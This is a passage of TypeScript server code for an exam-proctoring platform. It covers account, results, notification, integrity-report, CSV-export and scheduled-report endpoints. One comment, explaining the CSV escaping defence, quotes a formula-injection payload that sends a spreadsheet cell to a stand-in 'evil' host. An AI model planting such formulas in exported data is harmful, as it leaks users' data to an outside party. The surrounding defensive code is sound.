});

// One-time exception to the rule above (candidates can't self-service their
// password): when a student is issued a password they didn't choose —
// initial invite, bulk import, resend, or an admin reset — mustChangePassword
// is set, and this is the only endpoint that will honor it. It's consumed
// (cleared) the instant it succeeds, so it can't be used as a general
// self-service password-change route; every password after this first one
// still goes through an administrator via POST /api/me/password above.
app.post("/api/me/complete-password-setup", requireAuth, validate(passwordChangeSchema), async (req, res) => {
  const user = currentUser(req)!;
  if (!user.mustChangePassword) return res.status(400).json({ error: "No password change is required on this account." });
  const { current, password } = req.body ?? {};
  if (!password || String(password).length < 12) return res.status(400).json({ error: "New password must be at least 12 characters." });
  if (!current || !(await bcrypt.compare(String(current), user.passwordHash))) return res.status(400).json({ error: "Current password is incorrect." });
  // Must run before the tokenVersion bump below: recordAudit() re-resolves the
  // actor via currentUser(req), which re-checks this same request's JWT "tv"
  // claim against user.tokenVersion — bumping that first would invalidate the
  // very session that's making this request, misattributing the entry to
  // "System" instead of the student.
  await recordAudit(req, "account.first_password_set", user.name);
  user.passwordHash = await bcrypt.hash(String(password), BCRYPT_COST);
  user.mustChangePassword = false;
  user.tokenVersion = (user.tokenVersion ?? 0) + 1; // revoke the temp-password-derived session
  await db.upsert("users", user);
  await issueSession(req, res, user);
  res.json({ ok: true });
});

// Self-service account profile (name, contact, avatar, notification prefs).
app.patch("/api/me/profile", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const b = req.body ?? {};
  if (typeof b.name === "string" && b.name.trim()) user.name = b.name.trim().slice(0, 120);
  if (typeof b.phone === "string") { const p = b.phone.trim().slice(0, 40); user.phone = p ? encryptString(p) : undefined; }
  if (typeof b.gender === "string") user.gender = ["male", "female", "other", ""].includes(b.gender.toLowerCase()) ? (b.gender || undefined) : user.gender;
  if (typeof b.avatarUrl === "string") {
    // Accept a small data-URL image, or empty string to clear it.
    if (b.avatarUrl === "") user.avatarUrl = undefined;
    else if (b.avatarUrl.startsWith("data:image/") && b.avatarUrl.length <= 400_000) user.avatarUrl = encryptString(b.avatarUrl);
  }
  if (b.notificationPrefs && typeof b.notificationPrefs === "object") {
    user.notificationPrefs = {
      announcements: !!b.notificationPrefs.announcements,
      results: !!b.notificationPrefs.results,
      reminders: !!b.notificationPrefs.reminders,
    };
  }
  await db.upsert("users", user);
  res.json({ user: toSafeUser(user) });
});

// Real session management — "see my devices, kill just this one" — layered
// on top of tokenVersion's existing "revoke everything" logout button.
app.get("/api/me/sessions", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const currentId = currentSessionId(req);
  const sessions = listSessions("user", user.id).map((s) => ({ ...s, isCurrent: s.id === currentId }));
  res.json({ sessions });
});

app.post("/api/me/sessions/:id/revoke", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const ok = await revokeSession("user", user.id, String(req.params.id));
  if (!ok) return res.status(404).json({ error: "Session not found." });
  await recordAudit(req, "session.revoked", `Revoked one session for ${user.name} <${user.email}>`);
  res.json({ ok: true });
});

const examById = (id: string) => db.data!.exams.find((e) => e.id === id);

app.get("/api/my/results", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const mine = db.data!.attempts.filter((a) => a.candidateId === user.id && a.status === "submitted" && !examById(a.examId)?.practice);
  const evMap = await proctorStore.forAttempts(mine.map((a) => a.id));
  const results = mine
    .map((a) => {
      const exam = examById(a.examId);
      const cert = db.data!.certificates.find((c) => c.attemptId === a.id);
      const releaseAt = resultsHeldUntil(exam);
      const held = !!releaseAt && new Date(releaseAt).getTime() > Date.now();
      return {
        attemptId: a.id, examTitle: exam?.title ?? "Examination", examCode: exam?.code ?? "",
        score: held ? null : (a.score ?? 0), passed: held ? null : (a.passed ?? false),
        gradingStatus: a.gradingStatus ?? "auto_graded",
        held, releaseAt: held ? releaseAt : null,
        letter: held ? null : letterFor(a.score ?? 0, exam?.gradeBands),
        submittedAt: a.submittedAt, integrity: scoreOf(cleanEvents(evMap.get(a.id) ?? [], a.submittedAt)), passingScore: exam?.passingScore ?? 0,
        certNumber: cert?.certNumber ?? null,
      };
    })
    .sort((a, b) => (b.submittedAt ?? "").localeCompare(a.submittedAt ?? ""));
  res.json({ results });
});

app.get("/api/my/attendance", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const rows = db.data!.registrations
    .filter((r) => r.candidateId === user.id)
    .map((r) => {
      const exam = examById(r.examId);
      if (exam?.practice) return null;
      const attempt = db.data!.attempts.filter((a) => a.registrationId === r.id).sort((a, b) => b.startedAt.localeCompare(a.startedAt))[0] ?? null;
      return {
        examTitle: exam?.title ?? "Examination", examCode: exam?.code ?? "",
        status: attendanceFor(r, exam), scheduled: r.scheduledStart ?? exam?.availableFrom ?? null,
        checkedInAt: r.checkedInAt ?? null, submittedAt: attempt?.submittedAt ?? null,
      };
    })
    .filter(Boolean)
    .sort((a, b) => (b!.scheduled ?? "").localeCompare(a!.scheduled ?? ""));
  res.json({ attendance: rows });
});

// Real license/trial status for the signed-in user's own school — powers the
// trial banner in AdminShell. Deliberately requireAuth (not staff-only): the
// data itself (plan name, trial days left) isn't sensitive, and only the
// admin UI actually calls it.
app.get("/api/my/license-status", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const tenant = user.tenantId ? db.data!.tenants.find((t) => t.id === user.tenantId) : null;
  if (!tenant) return res.json({ licenseStatus: null, planName: null, daysLeft: null });
  const plan = tenant.planId ? db.data!.plans.find((p) => p.id === tenant.planId) : null;
  const daysLeft = tenant.licenseExpiresAt ? Math.ceil((new Date(tenant.licenseExpiresAt).getTime() - Date.now()) / 86_400_000) : null;
  res.json({ licenseStatus: tenant.licenseStatus ?? null, planName: plan?.name ?? null, daysLeft });
});

app.get("/api/my/summary", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const myAttempts = db.data!.attempts.filter((a) => a.candidateId === user.id && a.status === "submitted" && !examById(a.examId)?.practice);
  const scores = myAttempts.map((a) => a.score ?? 0);
  const regs = db.data!.registrations.filter((r) => r.candidateId === user.id && !examById(r.examId)?.practice);

  res.json({
    enrolled: regs.length,
    completed: myAttempts.length,
    pending: regs.filter((r) => r.status !== "submitted" && r.approval === "confirmed").length,
    awaitingApproval: regs.filter((r) => r.approval === "pending").length,
    avgScore: scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : null,
    passed: myAttempts.filter((a) => a.passed).length,
    // Read-only: the streak is earned by sitting exams/practice, not by visiting.
    streak: displayStreak(user.lastActiveDay, user.streak, Date.now()),
  });
});

// The candidate's own monthly average score alongside an anonymized
// institution-wide average for the same months — no other candidate's
// individual data is exposed, just an aggregate.
app.get("/api/my/score-trend", requireAuth, (req, res) => {
  const user = currentUser(req)!;
  const monthKey = (iso: string) => iso.slice(0, 7); // "YYYY-MM"
  const submitted = db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === user.tenantId && a.submittedAt && typeof a.score === "number" && !examById(a.examId)?.practice);

  const months: string[] = [];
  const cursor = new Date();
  cursor.setDate(1);
  for (let i = 5; i >= 0; i--) {
    const d = new Date(cursor.getFullYear(), cursor.getMonth() - i, 1);
    months.push(`${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}`);
  }

  const trend = months.map((key) => {
    const inMonth = submitted.filter((a) => monthKey(a.submittedAt!) === key);
    const mine = inMonth.filter((a) => a.candidateId === user.id);
    const avg = (rows: typeof inMonth) => rows.length ? Math.round(rows.reduce((s, a) => s + (a.score ?? 0), 0) / rows.length) : null;
    const label = new Date(`${key}-01`).toLocaleDateString(undefined, { month: "short" });
    return { month: label, myScore: avg(mine), classAvg: avg(inMonth) };
  });

  res.json({ trend });
});

app.get("/api/practice", requireAuth, async (req, res) => {
  const user = currentUser(req)!;
  const practiceExams = db.data!.exams.filter((e) => e.status === "published" && e.practice && e.tenantId === user.tenantId);
  const items: Array<{ exam: { id: string; title: string; code: string; description: string; subject: string | null; durationMinutes: number; questionCount: number }; registrationId: string; lastScore: number | null; inProgress: boolean; inProgressPct: number | null }> = [];
  const registrationIds: string[] = [];
  for (const exam of practiceExams) {
    let reg = db.data!.registrations.find((r) => r.candidateId === user.id && r.examId === exam.id);
    if (!reg) {
      reg = { id: nanoid(10), tenantId: user.tenantId, examId: exam.id, candidateId: user.id, status: "registered", approval: "confirmed", scheduledStart: null, systemCheckPassed: true, createdAt: now() };
      db.data!.registrations.push(reg);
      await db.upsert("registrations", reg);
    }
    registrationIds.push(reg.id);
    const attempt = db.data!.attempts.filter((a) => a.registrationId === reg!.id).sort((a, b) => b.startedAt.localeCompare(a.startedAt))[0] ?? null;
    const questionCount = db.data!.questions.filter((q) => q.examId === exam.id).length;
    const inProgress = attempt?.status === "in_progress";
    // Real "how far in" for the Continue card's progress bar — how many of this
    // attempt's own answers are filled in, not a guessed/animated number.
    let inProgressPct: number | null = null;
    if (inProgress && attempt) {
      const answered = (await answerStore.forAttempt(attempt.id)).filter((a) => a.value && a.value.trim()).length;
      inProgressPct = questionCount ? Math.round((answered / questionCount) * 100) : 0;
    }
    items.push({
      exam: { id: exam.id, title: exam.title, code: exam.code, description: exam.description, subject: exam.subject ?? null, durationMinutes: exam.durationMinutes, questionCount },
      registrationId: reg.id,
      lastScore: attempt?.status === "submitted" ? (attempt.score ?? null) : null,
      inProgress,
      inProgressPct,
    });
  }
  // Real recent-attempt history across all practice exams — used to render a genuine
  // "Recent History" list rather than fabricating session data.
  const history = db.data!.attempts
    .filter((a) => registrationIds.includes(a.registrationId) && a.status === "submitted" && a.submittedAt)
    .sort((a, b) => b.submittedAt!.localeCompare(a.submittedAt!))
    .slice(0, 8)
    .map((a) => {
      const reg = db.data!.registrations.find((r) => r.id === a.registrationId)!;
      const exam = db.data!.exams.find((e) => e.id === reg.examId);
      return { id: a.id, examTitle: exam?.title ?? "—", score: a.score ?? null, passed: a.passed, submittedAt: a.submittedAt!, durationMinutes: a.durationMinutes };
    });
  // Same account-level study streak shown on the Dashboard — real, not practice-specific.
  const streak = displayStreak(user.lastActiveDay, user.streak, Date.now());
  res.json({ items, history, streak });
});

// Candidate-facing: in-app announcements visible to the logged-in user's audience.
app.get("/api/announcements", requireAuth, (req, res) => {
  const u = currentUser(req)!;
  const auds = audiencesFor(u.role);
  const myReads = new Set(db.data!.announcementReads.filter((r) => r.candidateId === u.id).map((r) => r.announcementId));
  const announcements = db.data!.announcements
    .filter((a) => a.tenantId === u.tenantId && a.status === "sent" && a.channels.includes("in_app") && auds.includes(a.audience))
    .sort((a, b) => (b.sentAt ?? b.createdAt).localeCompare(a.sentAt ?? a.createdAt))
    .map((a) => ({
      id: a.id, title: a.title, message: a.message, priority: a.priority, sentAt: a.sentAt ?? a.createdAt,
      pinned: !!a.pinned, department: a.department ?? null,
      author: db.data!.users.find((x) => x.id === a.createdBy)?.name ?? "Administration",
      read: myReads.has(a.id),
    }));
  res.json({ announcements });
});

app.post("/api/announcements/:id/read", requireAuth, async (req, res) => {
  const u = currentUser(req)!;
  const id = String(req.params.id);
  const auds = audiencesFor(u.role);
  const ann = db.data!.announcements.find((a) => a.id === id && a.tenantId === u.tenantId);
  if (!ann || !auds.includes(ann.audience)) return res.status(404).json({ error: "Announcement not found." });
  if (!db.data!.announcementReads.some((r) => r.announcementId === id && r.candidateId === u.id)) {
    const read: AnnouncementRead = { id: nanoid(10), tenantId: u.tenantId, announcementId: id, candidateId: u.id, readAt: now() };
    db.data!.announcementReads.push(read);
    await db.upsert("announcementReads", read);
  }
  res.json({ ok: true });
});

app.post("/api/announcements/read-all", requireAuth, async (req, res) => {
  const u = currentUser(req)!;
  const auds = audiencesFor(u.role);
  const visible = db.data!.announcements.filter((a) => a.tenantId === u.tenantId && a.status === "sent" && a.channels.includes("in_app") && auds.includes(a.audience));
  const already = new Set(db.data!.announcementReads.filter((r) => r.candidateId === u.id).map((r) => r.announcementId));
  for (const a of visible) {
    if (already.has(a.id)) continue;
    const read: AnnouncementRead = { id: nanoid(10), tenantId: u.tenantId, announcementId: a.id, candidateId: u.id, readAt: now() };
    db.data!.announcementReads.push(read);
    await db.upsert("announcementReads", read);
  }
  res.json({ ok: true });
});

// Unified notification feed — derived from live data (no stored model). Candidates
// see results, exam reminders and announcements; staff see grading, recent
// submissions and announcements. Read state is tracked on the client.
app.get("/api/notifications", requireAuth, (req, res) => {
  const u = currentUser(req)!;
  const examName = (id: string) => db.data!.exams.find((e) => e.id === id)?.title ?? "Examination";
  const isPractice = (id: string) => !!db.data!.exams.find((e) => e.id === id)?.practice;
  type N = { id: string; type: string; title: string; body: string; at: string; link: string; readAt?: string | null };
  const items: N[] = [];
  const now = Date.now();

  // Real, persisted platform notifications (maintenance/security/billing/
  // tenant/license) merged into this same feed — one list for the user to
  // look at, not a second parallel notifications UI.
  for (const n of listNotificationsFor("user", u.id)) {
    items.push({ id: `plat-${n.id}`, type: n.category, title: n.title, body: n.body, at: n.createdAt, link: n.link ?? "/notifications", readAt: n.readAt });
  }

  if (u.role === "candidate") {
    for (const a of db.data!.attempts.filter((x) => x.candidateId === u.id && x.status === "submitted" && !isPractice(x.examId))) {
      const title = examName(a.examId);
      if (a.gradingStatus === "pending_review") {
        items.push({ id: `res-${a.id}`, type: "result", title: `${title} — awaiting grading`, body: "Your written answers are being reviewed.", at: a.submittedAt ?? "", link: `/attempts/${a.id}/result` });
      } else {
        items.push({ id: `res-${a.id}`, type: "result", title: `${title} result available`, body: `You scored ${a.score ?? 0}%${a.passed ? " — passed" : ""}.`, at: a.releasedAt ?? a.submittedAt ?? "", link: `/attempts/${a.id}/result` });
      }
    }
    for (const r of db.data!.registrations.filter((x) => x.candidateId === u.id && x.approval === "confirmed" && x.status !== "submitted")) {
      const exam = db.data!.exams.find((e) => e.id === r.examId);
      const iso = r.scheduledStart || exam?.availableFrom;
      if (!iso) continue;
      const t = new Date(iso).getTime();
      if (t > now && t - now < 72 * 3600_000) {
        items.push({ id: `rem-${r.id}`, type: "reminder", title: `${exam?.title ?? "Exam"} starts soon`, body: `Scheduled for ${new Date(iso).toLocaleString()}.`, at: new Date(now).toISOString(), link: `/exams/${r.id}/checkin` });
      }
    }
    for (const a of db.data!.announcements.filter((x) => x.tenantId === u.tenantId && x.status === "sent" && x.channels.includes("in_app") && ["everyone", "students"].includes(x.audience))) {
      items.push({ id: `ann-${a.id}`, type: "announcement", title: a.title, body: a.message, at: a.sentAt ?? a.createdAt, link: "/announcements" });
    }
    // New/updated library resources the student can see, published in the last 14 days.
    const recentCutoff = now - 14 * 24 * 3600_000;
    for (const b of db.data!.books.filter((x) => x.tenantId === u.tenantId && x.status === "published" && studentCanSeeBook(x, u))) {
      const at = b.updatedAt ?? b.createdAt;
      if (new Date(at).getTime() > recentCutoff) {
        items.push({ id: `book-${b.id}-${at}`, type: "resource", title: `New library resource: ${b.title}`, body: `${b.resourceType} added to the library.`, at, link: "/library" });
      }
    }
  } else {
    const pending = db.data!.attempts.filter((a) => a.gradingStatus === "pending_review" && a.tenantId === u.tenantId).length;
    if (pending > 0) items.push({ id: "grading", type: "grading", title: `${pending} answer${pending === 1 ? "" : "s"} awaiting grading`, body: "Review and release results.", at: new Date(now).toISOString(), link: "/admin/grading" });
    const dayAgo = now - 24 * 3600_000;
    const recent = db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === u.tenantId && a.submittedAt && new Date(a.submittedAt).getTime() > dayAgo).slice(-20);
    for (const a of recent) {
      items.push({ id: `sub-${a.id}`, type: "submission", title: `New submission · ${examName(a.examId)}`, body: `${db.data!.users.find((x) => x.id === a.candidateId)?.name ?? "A candidate"} submitted.`, at: a.submittedAt ?? "", link: `/admin/attempts/${a.id}` });
    }
    for (const a of db.data!.announcements.filter((x) => x.tenantId === u.tenantId && x.status === "sent" && x.channels.includes("in_app") && ["everyone", "admins"].includes(x.audience))) {
      items.push({ id: `ann-${a.id}`, type: "announcement", title: a.title, body: a.message, at: a.sentAt ?? a.createdAt, link: "/admin/communication" });
    }
  }

  items.sort((a, b) => (b.at ?? "").localeCompare(a.at ?? ""));
  res.json({ notifications: items.slice(0, 60) });
});

// Marks one real, persisted notification read — the "plat-" prefix in the
// feed above is stripped by the caller before hitting this (the id here is
// the underlying PlatformNotification id, not the feed item's display id).
app.post("/api/notifications/:id/read", requireAuth, async (req, res) => {
  const u = currentUser(req)!;
  const ok = await markNotificationRead("user", u.id, String(req.params.id));
  if (!ok) return res.status(404).json({ error: "Notification not found." });
  res.json({ ok: true });
});

// Super Admins had no notification feed at all before — real platform
// notifications only (no derived/synthetic items, unlike the tenant feed
// above, since there's no equivalent "your submissions/results" concept here).
app.get("/api/super-admin/notifications", requireSuperAdmin, (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  res.json({ notifications: listNotificationsFor("superAdmin", superAdmin.id).slice(0, 60) });
});
app.post("/api/super-admin/notifications/:id/read", requireSuperAdmin, async (req, res) => {
  const superAdmin = currentSuperAdmin(req)!;
  const ok = await markNotificationRead("superAdmin", superAdmin.id, String(req.params.id));
  if (!ok) return res.status(404).json({ error: "Notification not found." });
  res.json({ ok: true });
});

// ---- admin: Integrity — cross-exam proctoring overview ----
app.get("/api/admin/integrity", requirePermission("results.view"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const submitted = db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId);
  const usersById = new Map(db.data!.users.map((u) => [u.id, u]));
  const examsById = new Map(db.data!.exams.map((e) => [e.id, e]));
  const userName = (id: string) => usersById.get(id)?.name ?? "Candidate";
  const examOf = (id: string) => examsById.get(id);
  const evMap = await proctorStore.forAttempts(submitted.map((a) => a.id));
  const flaggedAll = [...evMap.values()].flat().filter((e) => e.severity !== "info");

  const perAttempt = submitted.map((a) => {
    const events = evMap.get(a.id) ?? [];
    const flags = events.filter((e) => e.severity !== "info");
    return {
      attemptId: a.id,
      candidate: userName(a.candidateId),
      exam: examOf(a.examId)?.title ?? "Examination",
      integrity: scoreOf(events),
      flags: flags.length,
      highFlags: flags.filter((e) => e.severity === "high").length,
      submittedAt: a.submittedAt,
    };
  });

  // Aggregate event types across every attempt.
  const groups = new Map<string, { type: string; severity: string; count: number }>();
  for (const e of flaggedAll) {
    const g = groups.get(e.type) ?? { type: e.type, severity: e.severity, count: 0 };
    g.count += 1;
    if ((SEVERITY_WEIGHT[e.severity] ?? 0) > (SEVERITY_WEIGHT[g.severity] ?? 0)) g.severity = e.severity;
    groups.set(e.type, g);
  }
  const byType = [...groups.values()].sort((a, b) => b.count - a.count);

  // Calculator usage — reporting only, not a violation indicator (calculator
  // events are info-severity and never appear in `flaggedAll`/`byType` above).
  // Pairs each open with the next close on the same attempt to estimate time spent.
  const calcUsage = new Map<string, { opens: number; totalMs: number }>();
  for (const a of submitted) {
    const calcEvents = (evMap.get(a.id) ?? [])
      .filter((e) => e.type === "calculator_open" || e.type === "calculator_close")
      .sort((x, y) => x.at.localeCompare(y.at));
    if (calcEvents.length === 0) continue;
    const name = userName(a.candidateId);
    const entry = calcUsage.get(name) ?? { opens: 0, totalMs: 0 };
    let openAt: number | null = null;
    for (const e of calcEvents) {
      if (e.type === "calculator_open") { entry.opens += 1; openAt = new Date(e.at).getTime(); }
      else if (openAt !== null) { entry.totalMs += Math.max(0, new Date(e.at).getTime() - openAt); openAt = null; }
    }
    calcUsage.set(name, entry);
  }
  const calculatorUsage = [...calcUsage.entries()]
    .map(([candidate, v]) => ({ candidate, opens: v.opens, minutes: Math.round((v.totalMs / 60_000) * 10) / 10 }))
    .sort((a, b) => b.opens - a.opens);

  // Media usage — reporting only, not a violation indicator (media_play/pause/
  // replay are info-severity and never appear in flaggedAll/byType above).
  // Pairs each play with the next pause on the same attempt to estimate time
  // spent, same approach as calculator usage above.
  const mediaUsageMap = new Map<string, { plays: number; replays: number; totalMs: number }>();
  for (const a of submitted) {
    const mediaEvents = (evMap.get(a.id) ?? [])
      .filter((e) => e.type === "media_play" || e.type === "media_pause" || e.type === "media_replay")
      .sort((x, y) => x.at.localeCompare(y.at));
    if (mediaEvents.length === 0) continue;
    const name = userName(a.candidateId);
    const entry = mediaUsageMap.get(name) ?? { plays: 0, replays: 0, totalMs: 0 };
    let playAt: number | null = null;
    for (const e of mediaEvents) {
      if (e.type === "media_play") { entry.plays += 1; playAt = new Date(e.at).getTime(); }
      else if (e.type === "media_pause" && playAt !== null) { entry.totalMs += Math.max(0, new Date(e.at).getTime() - playAt); playAt = null; }
      else if (e.type === "media_replay") entry.replays += 1;
    }
    mediaUsageMap.set(name, entry);
  }
  const mediaUsage = [...mediaUsageMap.entries()]
    .map(([candidate, v]) => ({ candidate, plays: v.plays, replays: v.replays, minutes: Math.round((v.totalMs / 60_000) * 10) / 10 }))
    .sort((a, b) => b.plays - a.plays);

  const integrities = perAttempt.map((p) => p.integrity);
  res.json({
    kpis: {
      attempts: submitted.length,
      avgIntegrity: integrities.length ? Math.round(integrities.reduce((p, c) => p + c, 0) / integrities.length) : null,
      totalFlags: perAttempt.reduce((s, p) => s + p.flags, 0),
      highFlags: perAttempt.reduce((s, p) => s + p.highFlags, 0),
      cleanSessions: perAttempt.filter((p) => p.flags === 0).length,
      flaggedSessions: perAttempt.filter((p) => p.flags > 0).length,
    },
    byType,
    calculatorUsage,
    mediaUsage,
    flagged: perAttempt.sort((a, b) => a.integrity - b.integrity || b.flags - a.flags),
  });
});

// ---- admin: Reports — summary + CSV exports ----
// Rows include candidate-controlled fields (self-set display name via
// /api/me/profile), so every cell must be defused against CSV/formula
// injection (CWE-1236): a name like `=HYPERLINK("http://evil/leak?"&A2,"x")`
// becomes a live, executing formula the moment an admin opens the export in
// Excel/Sheets/LibreOffice. Cells starting with =, +, -, @, or a tab/CR are
// prefixed with a single quote, which every major spreadsheet app renders as
// literal text instead of evaluating as a formula.
const csvEscape = (v: unknown) => {
  let s = String(v ?? "");
  if (/^[=+\-@\t\r]/.test(s)) s = "'" + s;
  return /[",\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
};
const toCsv = (headers: string[], rows: unknown[][]) =>
  [headers.join(","), ...rows.map((r) => r.map(csvEscape).join(","))].join("\n");

function sendCsv(res: Response, filename: string, csv: string) {
  res.setHeader("Content-Type", "text/csv; charset=utf-8");
  res.setHeader("Content-Disposition", `attachment; filename="${filename}"`);
  res.send(csv);
}

/** Build a report's CSV, optionally filtered to a [from, to] date range (YYYY-MM-DD,
 *  inclusive). Shared by the download endpoints and the scheduled-export sweep. */
async function buildReportCsv(tenantId: string | null, key: string, from?: string, to?: string): Promise<{ filename: string; csv: string } | null> {
  const inRange = (iso: string | null | undefined) => {
    if (!from && !to) return true;
    if (!iso) return false;            // undated rows are excluded once a range is set
    if (from && iso < from) return false;
    if (to && iso > to + "T23:59:59.999Z") return false;
    return true;
  };
  const userOf = (id: string) => db.data!.users.find((u) => u.id === id);
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id);

  if (key === "results") {
    const submitted = db.data!.attempts.filter((a) => a.tenantId === tenantId && a.status === "submitted" && inRange(a.submittedAt));
    const evMap = await proctorStore.forAttempts(submitted.map((a) => a.id));
    const rows = submitted.sort((a, b) => (b.submittedAt ?? "").localeCompare(a.submittedAt ?? "")).map((a) => {
      const u = userOf(a.candidateId); const exam = examOf(a.examId);
      return [u?.name ?? "", u?.email ?? "", exam?.title ?? "", exam?.code ?? "", a.score ?? 0, a.passed ? "Pass" : "Fail",
        scoreOf(cleanEvents(evMap.get(a.id) ?? [], a.submittedAt)), a.gradingStatus ?? "auto_graded", a.submittedAt ?? ""];
    });
    return { filename: "results.csv", csv: toCsv(["Student", "Email", "Exam", "Code", "Score", "Result", "Integrity", "Grading", "Submitted"], rows) };
  }
  if (key === "certificates") {
    const certs = db.data!.certificates.filter((c) => c.tenantId === tenantId && inRange(c.issuedAt)).sort((a, b) => b.issuedAt.localeCompare(a.issuedAt));
    const rows = certs.map((c) => [c.certNumber, userOf(c.candidateId)?.name ?? "", examOf(c.examId)?.title ?? "", c.score, c.issuedAt]);
    return { filename: "certificates.csv", csv: toCsv(["Certificate", "Student", "Exam", "Score", "Issued"], rows) };
  }
  if (key === "students") {
    const students = db.data!.users.filter((u) => u.tenantId === tenantId && u.role === "candidate");
    const studentIds = new Set(students.map((u) => u.id));
    const evMap = await proctorStore.forAttempts(db.data!.attempts.filter((a) => a.tenantId === tenantId && a.status === "submitted" && studentIds.has(a.candidateId)).map((a) => a.id));
    const rows = students.map((u) => {
      const attempts = db.data!.attempts.filter((a) => a.tenantId === tenantId && a.candidateId === u.id && a.status === "submitted" && inRange(a.submittedAt));
      const scores = attempts.map((a) => a.score ?? 0);
      const integrities = attempts.map((a) => scoreOf(cleanEvents(evMap.get(a.id) ?? [], a.submittedAt)));
      const last = attempts.map((a) => a.submittedAt).filter(Boolean).sort().pop() ?? "";
      return [u.name, u.email, db.data!.registrations.filter((r) => r.tenantId === tenantId && r.candidateId === u.id).length, attempts.length,
        scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : "",
        integrities.length ? Math.round(integrities.reduce((p, c) => p + c, 0) / integrities.length) : "",
        db.data!.certificates.filter((c) => c.tenantId === tenantId && c.candidateId === u.id).length, last];
    });
    return { filename: "students.csv", csv: toCsv(["Student", "Email", "Enrolled", "Completed", "AvgScore", "AvgIntegrity", "Certificates", "LastActivity"], rows) };
  }
  return null;
}

const REPORT_TITLES: Record<string, string> = { results: "Results report", students: "Student roster", certificates: "Certificate register" };

app.get("/api/admin/reports", requirePermission("results.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const submitted = db.data!.attempts.filter((a) => a.tenantId === tenantId && a.status === "submitted");
  const students = db.data!.users.filter((u) => u.tenantId === tenantId && u.role === "candidate").length;
  const exams = db.data!.exams.filter((e) => e.tenantId === tenantId).length;
  const certificates = db.data!.certificates.filter((c) => c.tenantId === tenantId).length;
  res.json({
    summary: { students, exams, attempts: submitted.length, certificates },
    reports: [
      { key: "results", title: "Results report", desc: "Every completed attempt with score, result, and integrity.", rows: submitted.length },
      { key: "students", title: "Student roster", desc: "All students with enrolment and performance aggregates.", rows: students },
      { key: "certificates", title: "Certificate register", desc: "All issued certificates for verification and records.", rows: certificates },
    ],
    scheduled: ((tenantId ? getOrgSettings(tenantId).scheduledReports : null) ?? []).map((s) => ({ ...s, title: REPORT_TITLES[s.reportKey] ?? s.reportKey })),
  });
});

const reportCsvHandler = (key: string) => async (req: Request, res: Response) => {
  const from = typeof req.query.from === "string" ? req.query.from : undefined;
  const to = typeof req.query.to === "string" ? req.query.to : undefined;
  const out = await buildReportCsv(currentTenantId(req), key, from, to);
  if (!out) return res.status(404).json({ error: "Unknown report." });
  sendCsv(res, out.filename, out.csv);
};
app.get("/api/admin/reports/results.csv", requirePermission("results.export"), reportCsvHandler("results"));
app.get("/api/admin/reports/students.csv", requirePermission("results.export"), reportCsvHandler("students"));
app.get("/api/admin/reports/certificates.csv", requirePermission("results.export"), reportCsvHandler("certificates"));

// ---- admin: scheduled report exports ----
app.post("/api/admin/reports/schedule", requirePermission("system.settings"), async (req, res) => {
  const b = req.body ?? {};
  const reportKey = b.reportKey;
  if (reportKey !== "results" && reportKey !== "students" && reportKey !== "certificates") return res.status(400).json({ error: "Pick a report." });
  const frequency = b.frequency === "daily" ? "daily" : "weekly";
  const recipients = Array.isArray(b.recipients) ? b.recipients.map((r: unknown) => String(r).trim()).filter(Boolean) : [];
  if (recipients.length === 0) return res.status(400).json({ error: "Add at least one recipient email." });
  const s = getOrgSettings(currentTenantId(req)!);
  s.scheduledReports = [...(s.scheduledReports ?? []), { id: nanoid(10), reportKey, frequency, recipients, lastSentAt: null }];
  await db.upsert("settings", s);
  await recordAudit(req, "report.scheduled", `${reportKey} · ${frequency} → ${recipients.join(", ")}`);
  res.json({ scheduled: s.scheduledReports });
});
app.delete("/api/admin/reports/schedule/:id", requirePermission("system.settings"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  s.scheduledReports = (s.scheduledReports ?? []).filter((x) => x.id !== req.params.id);
  await db.upsert("settings", s);
  res.json({ scheduled: s.scheduledReports });
});

/** Periodic sweep: email each due scheduled report (the trailing period's range) to its recipients, per tenant. */
async function reportSweep() {
  for (const tenant of db.data!.tenants) {
    const s = getOrgSettings(tenant.id);
    const list = s.scheduledReports ?? [];
    if (list.length === 0) continue;
    let changed = false;
    for (const sr of list) {
      const periodMs = sr.frequency === "daily" ? 24 * 3_600_000 : 7 * 24 * 3_600_000;
      const last = sr.lastSentAt ? new Date(sr.lastSentAt).getTime() : 0;
      if (Date.now() - last < periodMs) continue;
      const fromDate = new Date(Date.now() - periodMs).toISOString().slice(0, 10);
      const toDate = new Date().toISOString().slice(0, 10);
      const out = await buildReportCsv(tenant.id, sr.reportKey, fromDate, toDate);
      if (!out) continue;
      const title = REPORT_TITLES[sr.reportKey] ?? sr.reportKey;
      const subject = `Oriole ${sr.frequency} export — ${title} (${fromDate} to ${toDate})`;
      const body = `Your scheduled ${sr.frequency} "${title}" for ${fromDate} to ${toDate} is below as CSV — copy it into a spreadsheet.\n\n${out.csv}\n\n— Oriole`;
      for (const to of sr.recipients) { try { await sendMail(to, subject, body, undefined, tenant.id); } catch { /* best-effort */ } }
      sr.lastSentAt = now();
      changed = true;
    }
    if (changed) await db.upsert("settings", s);
  }
}

// ================================================================ INTEGRATIONS: webhooks + public API
function sign(secret: string, body: string): string {
  return "sha256=" + createHmac("sha256", secret).update(body).digest("hex");
}

/** Fire-and-forget: POST a signed JSON payload to every active webhook subscribed
 *  to `event`, for one tenant (`tenantId` null skips dispatch — no owning
 *  tenant to look up webhooks for). */
function dispatchWebhook(tenantId: string | null, event: WebhookEvent, data: Record<string, unknown>) {
  if (!tenantId) return;
  const s = getOrgSettings(tenantId);
  const hooks = (s.webhooks ?? []).filter((w) => w.active && w.events.includes(event));
